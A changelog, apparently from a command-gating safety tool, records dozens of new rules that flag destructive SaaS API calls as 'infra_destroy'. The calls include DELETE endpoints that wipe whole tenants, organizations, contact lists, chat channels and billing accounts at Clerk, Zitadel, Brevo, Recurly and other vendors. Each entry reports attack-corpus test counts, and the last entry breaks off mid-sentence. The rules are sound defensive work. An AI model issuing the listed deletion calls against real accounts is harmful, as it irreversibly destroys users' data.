# Changelog

## 0.21.452 - 2026-12-27

- Brevo and MailerLite list teardown
  now gate as infra_destroy. Brevo
  DELETE api.brevo.com/v3/contacts/
  folders/<id> permanently deletes the
  folder and all contact lists in it,
  and DELETE /v3/contacts/lists/<id>
  permanently deletes a whole contact
  list (contacts survive, official
  Brevo docs). MailerLite DELETE
  connect.mailerlite.com/api/groups/<id>
  deletes a whole subscriber group, its
  static list (subscribers survive,
  official MailerLite docs). Exact
  terminal, host-pinned, method
  included. Single contact and
  subscriber deletes, attribute,
  segment, and campaign deletes,
  creates, updates, reads, and
  generic-host or suffix-lookalike
  hosts stay allowed. Hotjar closed
  no-gate: its API is survey export
  plus single-user data deletion only.
- Corpus: 3752/3752 attacks blocked
  (10 new), 0/4262 benign controls
  blocked (13 new).

## 0.21.451 - 2026-12-27

- ActiveCampaign bulk teardown now
  gates as infra_destroy. Account API
  hosts are <account>.api-us1.com,
  <account>.api-eu1.com, and the legacy
  <account>.activehosted.com (official
  ActiveCampaign docs). DELETE
  /api/3/contacts/bulk_delete deletes
  many contacts in one call, with a
  deleteAll shape that wipes every
  subscribed contact;
  /api/3/accounts/bulk_delete,
  /api/3/campaigns/bulk_delete, and
  /api/3/messages/bulk_delete delete
  many accounts, campaigns, and
  messages at once;
  /api/3/group/bulk_delete deletes user
  groups (POST accepted with the same
  parameters); DELETE /api/3/lists/<id>
  deletes a whole mailing list, and
  DELETE /api/3/dealGroups/<id> deletes
  a pipeline with all its stages and
  deals. Exact terminal, host-pinned,
  method included. Single contact,
  account, campaign, message, and tag
  deletes, personalization-variable
  bulk delete, creates, updates, reads,
  and generic-host or suffix-lookalike
  hosts stay allowed.
- Corpus: 3742/3742 attacks blocked
  (14 new), 0/4249 benign controls
  blocked (16 new).

## 0.21.450 - 2026-12-27

- Hanko and Zitadel identity teardown
  now gate as infra_destroy. Hanko
  Cloud's Admin API base is
  <tenant>.hanko.io/admin, and DELETE
  /admin/organizations/<id> deletes the
  organization, cascading to its
  memberships and role bindings
  (official Hanko docs). Zitadel Cloud
  hosts are <instance>.zitadel.cloud;
  DELETE /v2/organizations/<id>, the
  legacy DELETE /management/v1/orgs/me,
  and the Connect RPC form POST
  /zitadel.org.v2.OrganizationService/
  DeleteOrganization delete the
  organization and all its resources,
  users, projects, and grants (official
  Zitadel docs and proto). Exact
  terminal, host-pinned, method
  included. Member, role, metadata,
  domain, and single-user deletes,
  creates, updates, reads, and
  generic-host or suffix-lookalike hosts
  stay allowed.
- Corpus: 3728/3728 attacks blocked
  (12 new), 0/4233 benign controls
  blocked (16 new).

## 0.21.449 - 2026-12-27

- Logto identity teardown now gates
  as infra_destroy. On the Logto Cloud
  API base cloud.logto.io, DELETE
  /api/tenants/<id> deletes the whole
  tenant (official Logto docs). On a
  tenant Management API base
  <tenant-id>.logto.app, DELETE
  /api/applications/<id> deletes the
  application and DELETE
  /api/organizations/<id> deletes the
  organization (official Logto docs).
  Exact terminal, host-pinned, method
  included. Organization member and
  application removal, application
  role and secret deletes, single-user
  deletes, creates, updates, reads,
  and generic-host or suffix-lookalike
  hosts stay allowed.
- Corpus: 3716/3716 attacks blocked
  (12 new), 0/4217 benign controls
  blocked (16 new).

## 0.21.448 - 2026-12-27

- Kinde and PropelAuth identity
  teardown now gate as infra_destroy.
  On the Kinde tenant domain
  <business>.kinde.com, DELETE
  /api/v1/organization/<code>
  permanently deletes the organization,
  removes all its users, and deletes
  its settings, feature flags, and
  data irreversibly, and DELETE
  /api/v1/applications/<id> permanently
  deletes the client application with
  its auth, token, and session settings
  and API links (official Kinde docs).
  On the PropelAuth environment Auth
  URL, by default
  <env>.propelauth.com, DELETE
  /api/backend/v1/org/<id> deletes the
  whole organization (official
  PropelAuth docs). Exact terminal,
  tenant-host-pinned, method included.
  Org invite, member, role, and
  permission deletes, application
  connection removal, single-user
  deletes, remove_user forms,
  pending-invite deletes, creates,
  updates, reads, and generic-host or
  suffix-lookalike hosts stay allowed.
  Privy checked and closed no-gate:
  its API deletes single users only,
  and app deletion is undocumented
  dashboard-only.
- Corpus: 3704/3704 attacks blocked
  (12 new), 0/4201 benign controls
  blocked (16 new).

## 0.21.447 - 2026-12-27

- Clerk identity teardown now gates
  as infra_destroy. DELETE
  /v1/organizations/<id> on
  api.clerk.com deletes the whole
  organization, and the Platform API
  spelling DELETE
  /v1/platform/applications/<id>
  permanently deletes the application
  and all its instances, dev and
  production user pools included
  (official Clerk docs). Exact
  terminal, host-pinned, method
  included. Membership, single-user,
  logo, favicon, domain, and OAuth
  application deletes, creates,
  updates, reads, and generic-host or
  suffix-lookalike hosts stay allowed.
  FastSpring, Polar, Creem, and Dodo
  checked and closed no-gate: no API
  account, store, or organization
  delete exists (dashboard or support
  only, scoped deletes).
- Corpus: 3692/3692 attacks blocked
  (10 new), 0/4185 benign controls
  blocked (14 new).

## 0.21.446 - 2026-12-27

- Recurly billing teardown now gates
  as infra_destroy. DELETE
  /accounts/<id> on v3.recurly.com
  deactivates the account, which
  permanently deletes its stored
  billing information and cancels
  every active subscription, and the
  v2 spelling DELETE /v2/accounts/<code>
  on a <site>.recurly.com host closes
  it the same way (official Recurly
  docs). Exact terminal, host-pinned,
  method included. Single subscription
  terminate, billing-info and
  external-account deletes, creates,
  updates, reads, and generic-host or
  suffix-lookalike hosts stay allowed.
  Chargebee customer and subscription
  delete already gated; Paddle has no
  customer delete (archive is
  reversible), so no gate there.
- Corpus: 3682/3682 attacks blocked
  (10 new), 0/4171 benign controls
  blocked (14 new).

## 0.21.445 - 2026-12-27

- Zuora / Maxio billing teardown now
  gates as infra_destroy. Zuora DELETE
  /v1/accounts/<key> and the CRUD
  spelling DELETE /v1/object/account/<id>
  on the rest*.zuora.com data-center
  hosts delete a whole customer billing
  account (official Zuora v1 API and
  data-center docs). Maxio Advanced
  Billing DELETE /customers/<id>.json on
  <site>.chargify.com or
  <site>.ebilling.maxio.com permanently
  deletes the customer record, which
  cannot be reversed (official Maxio
  docs). Exact terminal, host-pinned,
  method included. Subscription cancel,
  single contact, invoice, payment, and
  payment-profile deletes, creates,
  updates, reads, and generic-host or
  suffix-lookalike hosts stay allowed.
- Corpus: 3672/3672 attacks blocked
  (12 new), 0/4157 benign controls
  blocked (16 new).

## 0.21.444 - 2026-12-27

- Sendbird / CometChat / TalkJS chat
  teardown now gates as infra_destroy.
  Sendbird DELETE
  /v3/group_channels/<url> and
  /v3/open_channels/<url> on
  api-<app>.sendbird.com delete the
  whole channel with its messages
  (official Sendbird Chat Platform API
  docs). CometChat DELETE
  /v3/groups/<guid> on
  <app>.api-<region>.cometchat.io
  permanently deletes the group, and
  DELETE /v3/users/<uid> gates only
  with permanent true in the body,
  which irreversibly deletes the user
  with all messages and conversations;
  the default is a recoverable
  deactivation (official CometChat REST
  docs). TalkJS DELETE
  /v1/<app>/conversations/<id> on
  api.talkjs.com deletes the whole
  conversation (official TalkJS REST
  docs). Exact terminal, host-pinned,
  method included. Single message,
  metadata, member, participant, and
  role deletes, channel unhide, user
  deactivation, creates, updates,
  reads, and generic-host or
  suffix-lookalike hosts stay allowed.
- Corpus: 3660/3660 attacks blocked
  (12 new), 0/4141 benign controls
  blocked (16 new).

## 0.21.443 - 2026-12-27

- Ably / Daily realtime teardown now
  gates as infra_destroy. Ably DELETE
  /v1/apps/<id> on control.ably.net
  deletes the whole application with
  its channels, keys, rules, queues,
  and namespaces, and the CLI mirror
  `ably apps delete` permanently
  deletes an app, the bare form
  deleting the currently selected one
  (official Ably Control API and CLI
  docs). Daily DELETE /v1/batch/rooms
  on api.daily.co batch-deletes up to
  1000 rooms per request (official
  Daily REST docs). Exact terminal,
  host-pinned, method included. Ably
  namespace, queue, rule, and key
  deletes, app creates and updates,
  Daily single-room delete, batch room
  create, presence, reads, and
  generic-host or suffix-lookalike
  hosts stay allowed.
- Corpus: 3648/3648 attacks blocked
  (12 new), 0/4125 benign controls
  blocked (16 new).

## 0.21.442 - 2026-12-27

- Liveblocks teardown now gates as
  infra_destroy. DELETE /v2/rooms/<id>
  on api.liveblocks.io deletes a whole
  room that cannot be restored, and
  DELETE /v2/rooms/<id>/storage deletes
  all of the room's Storage data
  (official Liveblocks REST docs).
  Exact terminal, host-pinned, method
  included. Single thread, comment,
  version, and schema deletes, room
  creates and updates, broadcast,
  reads, and generic-host or
  suffix-lookalike hosts stay allowed.
- Corpus: 3636/3636 attacks blocked
  (12 new), 0/4109 benign controls
  blocked (16 new).

## 0.21.441 - 2026-12-27

- Typesense truncate now gates as
  infra_destroy. DELETE
  /collections/<name>/documents with
  truncate=true removes every document
  in the collection while keeping the
  collection and schema intact
  (official Typesense docs), the same
  shape as the Meilisearch
  delete-all-documents form already
  gated. Typesense-shaped host only
  (port 8108 or a typesense host
  label, including Typesense Cloud),
  exact terminal, method included. A
  scoped filter_by delete-by-query,
  truncate=false, one document,
  search, export, update-by-query,
  alias deletes, and generic-host
  lookalikes stay allowed, as do
  Meilisearch delete-by-filter and
  delete-by-batch scoped forms.
- Corpus: 3624/3624 attacks blocked
  (12 new), 0/4093 benign controls
  blocked (16 new).

## 0.21.440 - 2026-12-27

- Stream Chat teardown now gates as
  infra_destroy. POST /channels/delete
  on chat.stream-io-api.com bulk-deletes
  up to 100 channels and optionally all
  of their messages, and soft or hard
  deleted messages cannot be recovered
  (official Stream docs). POST
  /users/delete batch-deletes users and
  gates only with a hard or pruning
  mode for user, messages, or
  conversations, since the default is a
  restorable soft delete. POST
  /channels/<type>/<id>/truncate gates
  only with hard_delete true, which
  permanently deletes every message in
  the channel. The api/v2 prefixed forms
  are the same endpoints. Exact
  terminal, host-pinned, method
  included. Single channel and message
  deletes, soft user deletes, export,
  upsert, channel query, plain
  truncate, reads, and generic-host or
  suffix-lookalike hosts stay allowed.
- Corpus: 3612/3612 attacks blocked
  (12 new), 0/4077 benign controls
  blocked (16 new).

## 0.21.439 - 2026-12-27

- GitBook / ReadMe docs teardown now
  gates as infra_destroy. GitBook
  DELETE /v1/spaces/<id> on
  api.gitbook.com deletes a whole docs
  space, restorable from trash only
  within 7 days (official GitBook
  docs). ReadMe DELETE
  /v2/branches/<branch> on
  api.readme.com deletes a whole
  version/branch with its guides,
  recipes, and reference, restorable
  only 7 days, and the legacy DELETE
  /api/v1/version/<version> on
  dash.readme.com and dash.readme.io
  (both shown in official ReadMe docs)
  deletes a whole version. Exact
  terminal, host-pinned, method
  included. Collection, site, and
  site-space deletes, restore, single
  page, category, spec, and changelog
  deletes, branch creates, reads, and
  generic-host or suffix-lookalike
  hosts stay allowed.
- Corpus: 3600/3600 attacks blocked
  (12 new), 0/4061 benign controls
  blocked (16 new).

## 0.21.438 - 2026-12-27

- Zoom / Wistia teardown now gates as
  infra_destroy. Zoom DELETE
  /v2/users/<id>?action=delete on
  api.zoom.us permanently deletes the
  user and, absent transfer params,
  their meetings, webinars, and cloud
  recordings (official Zoom developer
  docs; the default action is
  disassociate, unlink only). Wistia
  DELETE /modern/folders/<id> on
  api.wistia.com deletes a folder and
  the media inside it, DELETE
  .../subfolders/bulk_delete deletes
  many subfolders with their media
  soft-deleted, and POST /modern/bulk
  with a delete operation batch-deletes
  up to 1000 records (official Wistia
  docs). Exact terminal, host-pinned,
  method included. Disassociate,
  single meeting, recording, media, and
  subfolder deletes, bulk non-delete
  operations, reads, and generic-host
  or suffix-lookalike hosts stay
  allowed.
- Corpus: 3588/3588 attacks blocked
  (12 new), 0/4045 benign controls
  blocked (16 new).

## 0.21.437 - 2026-12-27

- Sinch / Infobip bulk teardown now
  gates as infra_destroy. Sinch
  DELETE /v1/projects/<id>/contacts:
  deleteAll on <region>.conversation.
  api.sinch.com deletes all contacts
  under a project plus associated
  conversations and messages, and
  DELETE /v1/projects/<id>/contacts
  on <region>.conversationbatch.api.
  sinch.com deletes a batch of up to
  1000 contacts (official Sinch
  developer docs; region us/eu/br).
  Infobip DELETE /people/2/persons/
  batch and /people/2/companies/
  batch on <subdomain>.api.infobip.
  com batch-delete up to 1000 persons
  or companies (official Infobip
  docs). Exact terminal, host-pinned,
  method included. Single-contact/
  person/company deletes, batch
  creates and updates, reads, merge,
  removing persons from a company
  (unlink only), and generic-host or
  suffix-lookalike hosts stay allowed.
- Corpus: 3576/3576 attacks blocked
  (12 new), 0/4029 benign controls
  blocked (16 new).

## 0.21.436 - 2026-12-27

- NetSuite batch teardown now gates
  as infra_destroy. DELETE
  /services/rest/record/v1/
  <recordType>?ids=1,2 on
  <account>.suitetalk.api.
  netsuite.com deletes up to 100
  listed records of one type in one
  async batch request (official
  Oracle NetSuite deleteList docs).
  Gates only with 2+ ids in the ids
  parameter, internal or eid:
  external forms. Exact terminal,
  account-host-pinned, method
  included. Single-record deletes,
  a single-id batch, batch
  reads/creates/updates, and
  generic-host or suffix-lookalike
  hosts stay allowed. SAP core and
  the SuccessFactors/Ariba/Concur
  suites stay allowed too: OData
  single-entity deletes on tenant
  hosts, mass deletion is
  body-dependent, no host pin.
- Corpus: 3564/3564 attacks blocked
  (12 new), 0/4013 benign controls
  blocked (14 new).

## 0.21.435 - 2026-12-27

- Deel org-structure teardown now
  gates as infra_destroy. DELETE
  /rest/hris/
  organization_structures/<id>
  and the /external/<external_id>
  form, plus the /rest/v2
  equivalents, on api.letsdeel.com
  delete a whole HRIS org
  structure, the hierarchy holding
  its teams (official Deel
  developer docs). Exact terminal,
  host-pinned, method included.
  PATCH org structure, legal-entity
  archive, single-record deletes,
  bulk creates/updates, reads, and
  generic-host lookalikes stay
  allowed. Workday and Doodle stay
  allowed too: no official
  bulk-delete form verified for
  either.
- Corpus: 3552/3552 attacks blocked
  (12 new), 0/3999 benign controls
  blocked (13 new).

## 0.21.434 - 2026-12-27

- Rippling bulk teardown now
  gates as infra_destroy. POST
  /custom-objects/<api_name>/
  records/bulk-delete/ on
  rest.ripplingapis.com bulk
  deletes listed custom-object
  records in one request, and
  DELETE /custom-objects/
  <api_name>/ deletes the custom
  object itself, the model and
  database holding its records
  (official Rippling developer
  docs). Exact terminal,
  host-pinned, method included.
  Single record, field, and
  category deletes, bulk
  create/update, reads, and
  generic-host lookalikes stay
  allowed. Deputy, Homebase, and
  Acuity stay allowed too: no
  official bulk-delete form
  verified for any of them.
- Corpus: 3540/3540 attacks blocked
  (12 new), 0/3986 benign controls
  blocked (13 new).

## 0.21.433 - 2026-12-27

- Bullhorn bulk teardown now
  gates as infra_destroy. DELETE
  /rest-services/<corp>/entity/
  <type>/<id>,<id>,... on
  rest.bullhornstaffing.com (or a
  numbered swimlane host) hard
  deletes one or more
  hard-deletable entities,
  removing them from the
  database, and soft deletes the
  rest (official Bullhorn REST
  API docs). Exact terminal,
  host-pinned, method included,
  multi-id form only. Single
  entity deletes, to-many
  disassociation, mass updates,
  reads, and generic-host
  lookalikes stay allowed.
  SmartRecruiters and JazzHR stay
  allowed too: SmartRecruiters
  candidate delete is
  single-record only and the
  JazzHR API has no DELETE method
  at all, with no bulk form
  verified for either.
- Corpus: 3528/3528 attacks blocked
  (12 new), 0/3973 benign controls
  blocked (13 new).

## 0.21.432 - 2026-12-27

- ImageKit bulk teardown now
  gates as infra_destroy. POST
  /v1/files/batch/deleteByFileIds
  on api.imagekit.io permanently
  deletes up to 100 listed files
  and all their file versions in
  one request; there is no trash
  or restore (official ImageKit
  API docs). Exact terminal,
  host-pinned, method included.
  Single file and file-version
  deletes, bulk tag edits, copy,
  move, rename, cache purge,
  reads, and generic-host
  lookalikes stay allowed.
  Filestack and Transloadit stay
  allowed too: their file and
  template deletes are
  single-record only, with no
  bulk form verified.
- Corpus: 3516/3516 attacks blocked
  (12 new), 0/3960 benign controls
  blocked (14 new).

## 0.21.431 - 2026-12-27

- Microsoft Dataverse bulk
  teardown now gates as
  infra_destroy. POST
  /api/data/v9.2/BulkDelete
  submits an async bulk delete job
  over a query that can span
  multiple tables, deletes per
  cascade rules, and does not roll
  back on failure; with recoverable
  records off, records are
  permanently removed and cannot
  be recovered (official Microsoft
  Learn docs). POST
  /api/data/v9.2/DeleteMultiple
  deletes multiple elastic-table
  rows immediately in one request.
  Exact terminal, host-pinned to
  the org API hosts
  (<org>.api.crm.dynamics.com,
  regional crm<N> hosts, and the
  gov microsoftdynamics.us host),
  method included. Single-record
  deletes, CreateMultiple,
  UpdateMultiple, UpsertMultiple,
  reads, and generic-host
  lookalikes stay allowed.
  ServiceNow stays allowed too:
  its Table API delete is
  single-record only, with no bulk
  form verified.
- Corpus: 3504/3504 attacks blocked
  (12 new), 0/3946 benign controls
  blocked (14 new).

## 0.21.430 - 2026-12-27

- Kustomer bulk teardown now gates
  as infra_destroy. DELETE
  /v1/customers/bulk,
  /v1/conversations/bulk, and
  /v1/klasses/<name>/bulk on the
  org API host (<org>.api.
  kustomerapp.com) delete up to
  100 listed records per request
  in one async job; the official
  help center says deleting
  customers, conversations, and
  KObjects is permanent and cannot
  be undone. Exact terminal,
  host-pinned, method included.
  Single customer and conversation
  deletes, bulk creates and
  updates, merges, reads, and
  generic-host lookalikes stay
  allowed.
- Corpus: 3492/3492 attacks blocked
  (12 new), 0/3932 benign controls
  blocked (14 new).

## 0.21.429 - 2026-12-27

- Intercom bulk teardown now gates
  as infra_destroy. POST
  /companies/bulk/delete on
  api.intercom.io and the EU and AU
  regional API hosts permanently
  deletes up to 1,000 listed
  companies in one async job; the
  official docs say it can't be
  reversed. Exact terminal,
  host-pinned, method included.
  Single company and contact
  deletes, reads, creates, and
  generic-host lookalikes stay
  allowed. HubSpot batch archive is
  pinned benign: archived records
  can be restored within 90 days.
- Corpus: 3480/3480 attacks blocked
  (8 new), 0/3918 benign controls
  blocked (12 new).

## 0.21.428 - 2026-12-27

- Greenhouse bulk teardown now
  gates as infra_destroy. DELETE
  /v3/departments/bulk,
  /v3/offices/bulk, and
  /v3/notes/bulk on
  harvest.greenhouse.io queue
  irreversible deletion of every
  listed department, office, or
  candidate note in one request
  (official Harvest v3 docs).
  Exact terminal, host-pinned,
  method included. Single
  department, office, candidate,
  and note deletes, bulk updates
  and creates, custom-field-option
  archiving, reads, and
  generic-host lookalikes stay
  allowed. Airtable base and
  workspace deletes are pinned
  benign: both land in workspace
  trash, restorable for 30 days.
- Corpus: 3472/3472 attacks blocked
  (12 new), 0/3906 benign controls
  blocked (14 new).

## 0.21.427 - 2026-12-27

- Chatwoot and Miro teardown now
  gates as infra_destroy. DELETE
  /platform/api/v1/accounts/<id>
  deletes a whole Chatwoot account
  (tenant); the Platform API is
  self-hosted only, so the host
  varies and the platform path
  shape is the distinctive part.
  DELETE /v2/orgs/<org>/teams/<team>
  on api.miro.com deletes an
  Enterprise team (official Miro
  Teams API). Exact terminal,
  method included. Scoped agent-bot,
  team, account-user, board, and
  team-member deletes, reads,
  creates, and generic-host Miro
  lookalikes stay allowed.
- Corpus: 3460/3460 attacks blocked
  (8 new), 0/3892 benign controls
  blocked (12 new).

## 0.21.426 - 2026-12-27

- Mollie and Razorpay teardown
  now gates as infra_destroy. DELETE
  /v2/profiles/<id> on
  api.mollie.com deletes the payment
  profile; a deleted profile and its
  related credentials can no longer
  be used for accepting payments
  (official Mollie SDK/docs). DELETE
  /v2/accounts/<id> on
  api.razorpay.com deletes /
  suspends the sub-merchant account
  (official Razorpay SDK; partner
  accounts API). Exact terminal and
  host-pinned, method included.
  Scoped customer, profile-method,
  invoice, and account-document
  deletes, reads, and generic-host
  lookalikes stay allowed.
- Corpus: 3452/3452 attacks blocked
  (8 new), 0/3880 benign controls
  blocked (12 new).

## 0.21.425 - 2026-12-27

- Vonage, Bird, and Plivo teardown
  now gates as infra_destroy. DELETE
  /v2/applications/<id> on
  api.nexmo.com deletes the Vonage
  application container binding
  voice/messaging capabilities and
  numbers, no restore documented
  (official Vonage docs). DELETE
  /v1/organization/workspaces/<id> on
  eu1/us1.platform.bird.com ends
  access immediately, revokes API
  keys, and permanently purges data
  after 7 days (official Bird docs).
  DELETE /v1/Account/<auth_id>/
  Application/<app_id>/ on
  api.plivo.com permanently deletes
  the application and by default its
  associated endpoints (official
  Plivo docs). Exact terminal and
  host-pinned, method included.
  Scoped user, connector, endpoint,
  and member deletes, reads, and
  generic-host lookalikes stay
  allowed.
- Corpus: 3444/3444 attacks blocked
  (12 new), 0/3868 benign controls
  blocked (15 new).

## 0.21.424 - 2026-12-27

- Replicate and EasyPost teardown
  now gates as infra_destroy. DELETE
  /v1/models/<owner>/<name>/versions/
  <version_id> on api.replicate.com
  deletes the model version and all
  associated predictions including
  all output files (official
  Replicate docs). DELETE
  /v2/users/<id> on api.easypost.com
  removes a child sub-account with
  its own carrier credentials,
  analytics, and reports, with no
  restore documented (official
  EasyPost docs). Exact terminal and
  host-pinned, method included.
  Replicate model delete (private
  only, zero versions left),
  deployment and file deletes,
  EasyPost carrier-account, webhook,
  and tracker deletes, reads, and
  generic-host lookalikes stay
  allowed. Shippo stays ungated: no
  account teardown API form.
- Corpus: 3432/3432 attacks blocked
  (6 new), 0/3853 benign controls
  blocked (16 new).

## 0.21.423 - 2026-12-27

- Attio and Close CRM teardown now
  gates as infra_destroy. DELETE
  /v2/objects/<object> on
  api.attio.com deletes a custom
  object along with all of its
  records, destructive and cannot be
  undone, and DELETE
  /v2/activities/<activity> deletes
  the activity along with all of its
  records (official Attio docs). POST
  /api/v1/bulk_action/delete/ on
  api.close.com starts a query-driven
  bulk delete that can target the
  whole matching lead set in one
  call, not an ID list (official
  Close docs). Exact terminal and
  host-pinned, method included.
  Attio single-record, list-entry,
  note, task, and webhook deletes,
  Close single lead, contact, and
  opportunity deletes, bulk email
  and edit, reads, and generic-host
  lookalikes stay allowed. Pipedrive
  stays ungated: ID-list soft deletes
  with a 30-day restore.
- Corpus: 3426/3426 attacks blocked
  (9 new), 0/3837 benign controls
  blocked (20 new).

## 0.21.422 - 2026-12-27

- Dropbox Sign teardown now gates as
  infra_destroy. POST
  /v3/template/delete/<template_id>
  completely deletes the template,
  POST /v3/signature_request/remove/
  <signature_request_id> removes
  access to a completed request and
  is not reversible, DELETE
  /v3/team/destroy deletes the team,
  and DELETE /v3/api_app/<client_id>
  deletes an owned API app, all on
  api.hellosign.com (official API
  docs, verified at ship). Exact
  terminal and host-pinned, method
  included, so reads on the same
  paths stay allowed. Template
  reads and remove_user,
  signature_request cancel, send,
  and update, team remove_member
  and settings, api_app reads and
  updates, creates, and
  generic-host lookalikes stay
  allowed.
- Corpus: 3417/3417 attacks blocked
  (12 new), 0/3817 benign controls
  blocked (20 new).

## 0.21.421 - 2026-12-27

- Typebot forms teardown now gates as
  infra_destroy. DELETE
  /api/v1/workspaces/<id> on
  app.typebot.io deletes the whole
  workspace estate, with no trash or
  restore form documented (official
  API docs, verified at ship). Exact
  terminal and host-pinned; self-hosted
  Typebot stays ungated because the
  path shape is generic. Tally and
  Fillout workspace and form deletes
  are trash with restore windows, and
  Fillout has no form-delete API form
  at all, so neither gates. Typebot
  single-bot, per-bot results, and
  folder deletes, creates, reads, and
  generic-host lookalikes stay allowed.
- Corpus: 3405/3405 attacks blocked
  (3 new), 0/3797 benign controls
  blocked (11 new).

## 0.21.420 - 2026-12-27

- Help Scout and Gorgias support
  teardown now gates as infra_destroy.
  DELETE /v2/customers/<id> on
  api.helpscout.net hard-deletes the
  customer plus microsurvey responses
  and every conversation they
  participated in, no undo (official
  Mailbox API docs, verified at ship).
  DELETE /api/customers on
  <subdomain>.gorgias.com permanently
  deletes every customer in the ID
  list. Exact terminal and
  host-pinned. Help Scout conversation,
  organization, and customer
  sub-resource deletes, Gorgias single
  customer, ticket, and macro deletes
  and merge, Freshdesk ticket, contact,
  and company deletes (trash and soft
  delete with restore windows; no bulk
  or account delete API form verified),
  creates, reads, and generic-host
  lookalikes stay allowed.
- Corpus: 3402/3402 attacks blocked
  (6 new), 0/3786 benign controls
  blocked (13 new).

## 0.21.419 - 2026-12-27

- Mapbox dataset and tileset-source
  teardown now gates as infra_destroy.
  DELETE /datasets/v1/<username>/<id>
  on api.mapbox.com deletes the dataset
  and all features in it, and DELETE
  /tilesets/v1/sources/<username>/<id>
  permanently deletes a tileset source
  and all its files, not recoverable
  (official Datasets and Mapbox Tiling
  Service docs, verified at ship).
  Exact terminal and host-pinned. Mux
  single-asset deletes and Vimeo
  single-video deletes stay allowed
  (single named media item, routine
  lifecycle; no environment or account
  delete API form verified for either),
  as do Mapbox tileset deletes (derived
  artifact, source data survives),
  changeset, token, feature, style, and
  font deletes, creates, reads, and
  generic-host lookalikes.
- Corpus: 3396/3396 attacks blocked
  (6 new), 0/3773 benign controls
  blocked (12 new).

## 0.21.418 - 2026-12-27

- Novu and Knock notification teardown
  now gates as infra_destroy. DELETE
  /v1/environments/<id> on api.novu.co
  or eu.api.novu.co is irreversible and
  removes the environment and all its
  associated data. DELETE
  /v1/environments/<slug> on
  control.knock.app or
  control.eu.knock.app deletes a
  user-created environment, revokes
  every API key in it first, deletes
  all its branches, and cannot be
  restored; knock mapi
  /environments/<slug> with a DELETE
  method does the same from the CLI
  (path relative to /v1, verified in
  the official CLI docs). Exact
  terminal and host-pinned. Novu
  workflow and subscriber deletes,
  Knock workflow deletes and scoped
  mapi deletes, Courier tenant deletes
  (profiles and preferences survive,
  tenant recreatable; no workspace
  delete verified), creates, reads,
  and generic-host lookalikes stay
  allowed. Self-hosted Novu stays a
  known gap (arbitrary hostname).
- Corpus: 3390/3390 attacks blocked
  (8 new), 0/3761 benign controls
  blocked (11 new).

## 0.21.417 - 2026-12-27

- Honeybadger and Raygun teardown now
  gates as infra_destroy. DELETE
  /v3/projects/<id> and /v2/projects/<id>
  on app.honeybadger.io permanently
  deletes the project and all its data,
  and hb projects delete does the same
  from the CLI. DELETE
  /v3/applications/<id> on api.raygun.com
  deletes the whole application (separate
  applications:delete scope, no API
  confirmation; verified in the official
  Raygun OpenAPI spec). Exact terminal
  and host-pinned. Honeybadger
  environment and fault deletes, Raygun
  deployment and source-map deletes,
  creates, reads, and generic-host
  lookalikes stay allowed. Airbrake has
  no verified project-delete API, so
  nothing gates for it.
- Corpus: 3382/3382 attacks blocked
  (6 new), 0/3750 benign controls
  blocked (10 new).

## 0.21.416 - 2026-12-27

- BigCommerce and Coda teardown now gates
  as infra_destroy. DELETE
  /stores/<hash>/v2/customers on
  api.bigcommerce.com deletes all customers
  by default (up to 100 per batch) unless
  an id filter narrows it; the V3 form
  requires id:in and no-ops without one, so
  only the unfiltered V2 form gates. DELETE
  /apis/v1/docs/<id> on coda.io or
  docs.superhuman.com deletes the whole doc
  with every page, table, and row. Exact
  terminal and host-pinned. Single customer,
  product, and category deletes, filtered
  bulk deletes, Coda page, row, permission,
  and publish deletes, creates, updates, and
  reads stay allowed.
- Corpus: 3376/3376 attacks blocked
  (6 new), 0/3740 benign controls
  blocked (10 new).

## 0.21.415 - 2026-12-27

- Contentstack and Kontent.ai CMS teardown
  now gates as infra_destroy. DELETE
  /v3/stacks on a Contentstack CMA regional
  host deletes the whole stack (identified
  by the api_key header, so no id in the
  path), DELETE /v3/stacks/branches/<uid>
  deletes a branch and all content within
  it, and csdx cm:branches:delete does the
  same from the CLI. DELETE
  /v2/projects/<id> on manage.kontent.ai
  deletes the whole environment (the id is
  an environment id despite the projects
  path). Exact terminal and host-pinned,
  since the bare collection DELETE shape is
  generic. Entry, asset, content-type,
  environment, token, item, and webhook
  deletes, creates, updates, and reads stay
  allowed.
- Corpus: 3370/3370 attacks blocked
  (7 new), 0/3730 benign controls
  blocked (10 new).

## 0.21.414 - 2026-12-27

- Sanity and Contentful CMS teardown over
  HTTP now gates as infra_destroy (the CLIs
  already gated). DELETE
  /<vYYYY-MM-DD>/projects/<id>/datasets/<name>
  on api.sanity.io deletes the whole dataset
  and every document in it; DELETE
  /spaces/<id> on api.contentful.com or
  api.eu.contentful.com deletes the space
  and all its resources and cannot be
  undone, and DELETE
  /spaces/<id>/environments/<env> deletes
  the whole environment. Exact terminal and
  host-pinned, since the /spaces/<id> shape
  is generic. Dataset-alias, token, entry,
  asset, content-type, and api-key deletes,
  creates, updates, and reads stay allowed.
  Directus collection delete stays a known
  gap: self-hosted, no host to pin.
- Corpus: 3363/3363 attacks blocked
  (6 new), 0/3720 benign controls
  blocked (10 new).

## 0.21.413 - 2026-12-27

- DatoCMS and Storyblok CMS teardown now
  gates as infra_destroy. DELETE
  /sites/<id> on site-api.datocms.com
  deletes a whole DatoCMS project, POST
  /organizations/<id>/destroy destroys the
  organization, and POST /account/destroy
  deletes the account; DELETE
  /v1/spaces/<numeric id> on the Storyblok
  management hosts (mapi, api-us, api-ca,
  api-ap, app.storyblokchina.cn) deletes
  the whole space and cannot be undone.
  Exact terminal and host-pinned, since
  the /sites/<id> and /v1/spaces/<id>
  shapes are generic. Sandbox environment
  deletes, bulk item destroy,
  story/component/asset deletes, creates,
  updates, and reads stay allowed.
- Corpus: 3357/3357 attacks blocked
  (8 new), 0/3710 benign controls
  blocked (10 new).

## 0.21.412 - 2026-12-27

- Mailgun, Postmark, and Resend email
  teardown now gates as infra_destroy.
  DELETE /v3/domains/<name> on the Mailgun
  regional API hosts deletes the sending
  domain (the v4 domains API has no delete;
  DELETE stays on v3), DELETE /servers/<id>
  and /domains/<id> on api.postmarkapp.com
  permanently delete the server with all
  message streams and activity, or the
  sending domain, and DELETE
  /domains/<uuid> on api.resend.com
  permanently removes the sending domain
  with no restore. Exact terminal and
  host-pinned, since the /domains/<id>
  shape is generic. Credential, webhook,
  sender-signature, stream-archive,
  api-key, broadcast, and contact deletes,
  creates, and reads stay allowed.
- Corpus: 3349/3349 attacks blocked
  (6 new), 0/3700 benign controls
  blocked (10 new).

## 0.21.411 - 2026-12-27

- Activepieces Cloud project teardown now
  gates as infra_destroy. DELETE
  /api/v1/projects/<id> on
  cloud.activepieces.com deletes the whole
  project estate, so it gates. The self-hosted
